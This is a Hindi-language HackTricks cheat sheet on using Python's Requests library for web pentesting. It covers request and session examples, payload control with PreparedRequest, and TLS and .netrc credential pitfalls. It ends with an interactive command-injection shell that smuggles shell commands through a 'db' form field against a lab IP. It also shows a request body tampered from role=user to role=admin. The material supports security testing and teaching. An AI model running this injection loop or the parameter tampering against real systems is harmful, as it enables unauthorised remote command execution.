# <span class="translation-source-anchor" id="web-requests"></span>वेब अनुरोध

{{#include ../../banners/hacktricks-training.md}}

## Python Requests

इन उदाहरणों में Requests के दस्तावेज़ित अनुरोध तर्क, प्रतिक्रिया गुण, मल्टीपार्ट फ़ाइल ट्यूपल और सत्र उपयोग किए गए हैं।<sup>[[1]](#references)</sup> `verify=False` वाले उदाहरण TLS प्रमाणपत्र सत्यापन बंद करते हैं और इन्हें केवल नियंत्रित परीक्षण तक सीमित रखना चाहिए।<sup>[[1]](#references)</sup>

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {"<FILE_PARAMETER_NAME>" : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")




##### Example Functions
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match('<a href="\/info\/([^"]*)">' + name + '</a>', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## <span class="translation-source-anchor" id="prepared-requests-for-payload-control"></span>पेलोड पर नियंत्रण के लिए तैयार अनुरोध

एक `PreparedRequest` भेजे जाने से पहले अंतिम URL, हेडर और एन्कोड किया हुआ बॉडी दिखाता है। इसे `Session.prepare_request()` से बनाएँ (`Request.prepare()` के बजाय), जब सत्र कुकी या प्रमाणीकरण लागू करना आवश्यक हो; जब तैयार अनुरोध प्रवाह में पर्यावरण की प्रॉक्सी/CA सेटिंग भी लागू करनी हों, तो उन्हें स्पष्ट रूप से `merge_environment_settings()` के साथ मिलाएँ।<sup>[[1]](#references)</sup>

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

यह तब उपयोगी है, जब किसी एक्सप्लॉइट में गैर-मानक एन्कोडिंग की आवश्यकता हो या बनाए गए पेलोड की तुलना `response.request` में संग्रहीत अनुरोध से करनी हो। यह रॉ-HTTP प्रिमिटिव नहीं है: Requests हेडर को केस-असंवेदी मैपिंग में संग्रहीत करता है, इसलिए डुप्लिकेट नाम असाइन करने पर पिछला मान बदल जाता है। गलत फ़ॉर्म वाली अनुरोध पंक्तियों या [HTTP अनुरोध-स्मगलिंग परीक्षणों](../../pentesting-web/http-request-smuggling/README.md) के लिए आवश्यक अलग-अलग डुप्लिकेट `Content-Length`/`Transfer-Encoding` फ़ील्ड भेजने हेतु निचले-स्तर के सेंडर का उपयोग करें।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="session-isolation-implicit-credentials-and-tls-state"></span>सत्रों का पृथक्करण, अंतर्निहित क्रेडेंशियल और TLS स्थिति

डिफ़ॉल्ट रूप से कोई सत्र पर्यावरण कॉन्फ़िगरेशन पर भरोसा करता है। यदि स्पष्ट प्रमाणीकरण नहीं दिया गया है, तो Requests `.netrc` से Basic क्रेडेंशियल प्राप्त कर सकता है; यह पर्यावरण चर से प्रॉक्सी कॉन्फ़िगरेशन और CA बंडल के पथ भी आयात कर सकता है। हमलावर-नियंत्रित URL प्राप्त करने वाली स्क्रिप्टों के लिए, इन अंतर्निहित इनपुट को बंद करें और केवल इच्छित लैब प्रॉक्सी/CA को स्पष्ट रूप से कॉन्फ़िगर करें। 2.32.4 से पुराने रिलीज़ में दुर्भावनापूर्ण ढंग से बनाए गए URL दिए जाने पर गलत होस्ट के लिए `.netrc` क्रेडेंशियल चुने जा सकते थे, जबकि अपग्रेड संभव न होने पर `Session.trust_env = False` दस्तावेज़ित उपाय है।<sup>[[1]](#references)[[4]](#references)</sup>

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"  # Prefer a lab CA over verify=False
s.proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
```

`verify=False` का उपयोग करने वाले सत्र को सत्यापित TLS आवश्यक रखने वाले सत्रों से अलग रखें। Requests के 2.32.0 से पुराने संस्करणों में, पहले `verify=False` के साथ खोले गए कनेक्शन का बाद के उसी-ओरिजिन वाले अनुरोधों के लिए पुनः उपयोग हो सकता था, भले ही उन अनुरोधों में `verify=True` निर्दिष्ट हो; अपग्रेड करने से पूल-स्थिति की यह समस्या ठीक हो जाती है, लेकिन पृथक्करण से एक्सप्लॉइट स्क्रिप्टों का ऑडिट करना भी आसान हो जाता है।<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="reliable-exploit-loops"></span>विश्वसनीय एक्सप्लॉइट लूप

Requests में डिफ़ॉल्ट टाइमआउट नहीं होता। `(connect, read)` टाइमआउट कुल बीते समय की समय-सीमा नहीं है: read वाला भाग यह सीमित करता है कि प्राप्त बाइटों के बीच क्लाइंट कितनी देर प्रतीक्षा करता है। जब लक्ष्य `Location` को नियंत्रित करता हो, तो स्वचालित रीडायरेक्ट बंद करें और नया अनुरोध भेजने से पहले हर चरण की पुष्टि करें; रीडायरेक्ट चालू हों, तो `response.history` देखें। बड़े या अविश्वसनीय प्रतिसादों के लिए, `stream=True` का उपयोग करें, सीमित आकार के चंक्स में पढ़ें और संदर्भ प्रबंधक से प्रतिसाद बंद करें, ताकि पूल किया गया कनेक्शन मुक्त हो जाए।<sup>[[1]](#references)</sup>

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## <span class="translation-source-anchor" id="python-cmd-to-exploit-an-rce"></span>RCE का शोषण करने के लिए Python कमांड

कमांड लूप Python के `Cmd` का सबक्लास बनाता है; इसका `default` तरीका अपरिचित कमांड प्रीफ़िक्स संभालता है, `cmdloop` इनपुट पंक्तियों को भेजता है, और `re.DOTALL` निष्कर्षण पैटर्न को नई पंक्तियों तक फैलने देता है।<sup>[[2]](#references)[[3]](#references)</sup>

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1


term = Terminal()
term.cmdloop()
```



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Requests डेवलपर इंटरफ़ेस](https://requests.readthedocs.io/en/stable/api/)
- [2] [Python `cmd` — पंक्ति-आधारित कमांड इंटरप्रेटर के लिए सहायता](https://docs.python.org/3/library/cmd.html)
- [3] [Python `re` — रेगुलर एक्सप्रेशन ऑपरेशन](https://docs.python.org/3/library/re.html)
- [4] [दुर्भावनापूर्ण URL के माध्यम से `.netrc` क्रेडेंशियल लीक होने के प्रति Requests असुरक्षित](https://github.com/psf/requests/security/advisories/GHSA-9hjg-9r4m-mvj7)
- [5] [पहली रिक्वेस्ट `verify=False` के साथ करने के बाद Requests `Session` ऑब्जेक्ट आगे की रिक्वेस्ट को सत्यापित नहीं करता](https://github.com/psf/requests/security/advisories/GHSA-9wx4-h78v-vm56)
{{#include ../../banners/hacktricks-training.md}}
